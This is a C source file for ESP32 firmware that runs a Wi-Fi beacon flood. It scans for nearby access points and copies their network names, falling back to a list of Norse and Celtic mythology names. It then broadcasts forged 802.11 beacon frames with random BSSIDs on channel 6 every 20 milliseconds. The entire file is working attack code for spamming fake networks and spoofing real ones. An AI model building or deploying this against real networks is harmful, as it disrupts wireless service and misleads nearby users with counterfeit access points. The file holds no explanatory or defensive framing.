#include "esp_wifi.h"
#include "esp_random.h"
#include "esp_log.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "modes.h"
#include <string.h>
#include <stdlib.h>

#define TAG "beacon"

#define MAX_SSIDS       64
#define MIN_SCAN_RESULTS 3

char    ssid_pool[MAX_SSIDS][33];
uint8_t ssid_count = 0;

static const char *mythology_ssids[] = {
    // Norse
    "Odin", "Thor", "Freya", "Loki", "Baldur", "Tyr", "Heimdall",
    "Njord", "Skadi", "Frigg", "Mimir", "Bragi", "Vidar", "Hodr",
    "Ymir", "Fenrir", "Jormungandr", "Hel", "Sleipnir", "Ratatoskr",
    "Surtr", "Thrym", "Utgard", "Nidhogg", "Fafnir",
    "Brynhildr", "Sigrun", "Gondul", "Hildr", "Sigrdrifa",
    // Celtic
    "Dagda", "Morrigan", "Brigid", "Lugh", "Nuada", "Cernunnos",
    "Mannannan", "Danu", "Ogma", "Aengus", "Midir", "Bodb",
    "CuChulainn", "Fionn", "Oisin", "Niamh", "Scathach",
    "Epona", "Taranis", "Toutatis", "Sucellus", "Esus",
    "Arawn", "Rhiannon", "Pryderi", "Pwyll", "Gwydion",
    "Arianrhod", "Lleu", "Math", "Cerridwen", "Taliesin",
};
#define MYTHOLOGY_COUNT (sizeof(mythology_ssids) / sizeof(mythology_ssids[0]))

void build_ssid_pool(void) {
    wifi_scan_config_t scan_cfg = {
        .scan_type = WIFI_SCAN_TYPE_ACTIVE,
    };
    esp_wifi_scan_start(&scan_cfg, true);

    uint16_t ap_count = 0;
    esp_wifi_scan_get_ap_num(&ap_count);

    if (ap_count >= MIN_SCAN_RESULTS) {
        wifi_ap_record_t *records = malloc(ap_count * sizeof(wifi_ap_record_t));
        if (records) {
            esp_wifi_scan_get_ap_records(&ap_count, records);
            uint8_t n = (ap_count < MAX_SSIDS) ? ap_count : MAX_SSIDS;
            for (int i = 0; i < n; i++) {
                strncpy(ssid_pool[i], (char *)records[i].ssid, 32);
                ssid_pool[i][32] = '\0';
            }
            ssid_count = n;
            free(records);
        }
    }

    if (ssid_count < MIN_SCAN_RESULTS) {
        uint8_t n = (MYTHOLOGY_COUNT < MAX_SSIDS) ? MYTHOLOGY_COUNT : MAX_SSIDS;
        for (int i = 0; i < n; i++) {
            strncpy(ssid_pool[i], mythology_ssids[i], 32);
            ssid_pool[i][32] = '\0';
        }
        ssid_count = n;
    }
}

static const uint8_t beacon_template[] = {
    0x80, 0x00,                         // Frame Control: beacon
    0x00, 0x00,                         // Duration
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff, // Destination: broadcast
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // Source (BSSID) -- filled at runtime
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // BSSID -- filled at runtime
    0x00, 0x00,                         // Sequence Control
    0x00, 0x00, 0x00, 0x00,             // Timestamp (low 4 bytes)
    0x00, 0x00, 0x00, 0x00,             // Timestamp (high 4 bytes)
    0x64, 0x00,                         // Beacon Interval: 100 TU
    0x31, 0x04,                         // Capability Info: ESS, Privacy
};

static const uint8_t supported_rates[] = { 0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c };

static void random_bssid(uint8_t *mac) {
    esp_fill_random(mac, 6);
    mac[0] = (mac[0] & 0xfe) | 0x02;  // locally administered, unicast
}

static void send_beacon(const char *ssid) {
    uint8_t  ssid_len = (uint8_t)strlen(ssid);
    uint8_t  frame[128];
    uint8_t  bssid[6];
    random_bssid(bssid);

    memcpy(frame, beacon_template, sizeof(beacon_template));
    memcpy(&frame[10], bssid, 6);
    memcpy(&frame[16], bssid, 6);

    uint8_t pos = sizeof(beacon_template);

    frame[pos++] = 0x00;
    frame[pos++] = ssid_len;
    memcpy(&frame[pos], ssid, ssid_len);
    pos += ssid_len;

    frame[pos++] = 0x01;
    frame[pos++] = sizeof(supported_rates);
    memcpy(&frame[pos], supported_rates, sizeof(supported_rates));
    pos += sizeof(supported_rates);

    frame[pos++] = 0x03;
    frame[pos++] = 0x01;
    frame[pos++] = 6;  // channel 6

    esp_wifi_80211_tx(WIFI_IF_STA, frame, pos, false);
}

void beacon_flood_task(void *pvParameters) {
    uint8_t idx        = 0;
    bool    was_flood  = false;
    uint32_t tx_count  = 0;

    while (1) {
        if (current_mode == MODE_BEACON_FLOOD && ssid_count > 0) {
            if (!was_flood) {
                ESP_LOGI(TAG, "Beacon flood start -- %d SSIDs in pool", ssid_count);
                was_flood = true;
                tx_count  = 0;
            }
            send_beacon(ssid_pool[idx]);
            idx = (idx + 1) % ssid_count;
            tx_count++;
            if (tx_count % 200 == 0) {
                ESP_LOGI(TAG, "Flood running -- %lu frames sent", (unsigned long)tx_count);
            }
            vTaskDelay(pdMS_TO_TICKS(20));
        } else {
            if (was_flood) {
                ESP_LOGI(TAG, "Beacon flood stop -- %lu frames sent", (unsigned long)tx_count);
                was_flood = false;
            }
            vTaskDelay(pdMS_TO_TICKS(100));
        }
        taskYIELD();
    }
}
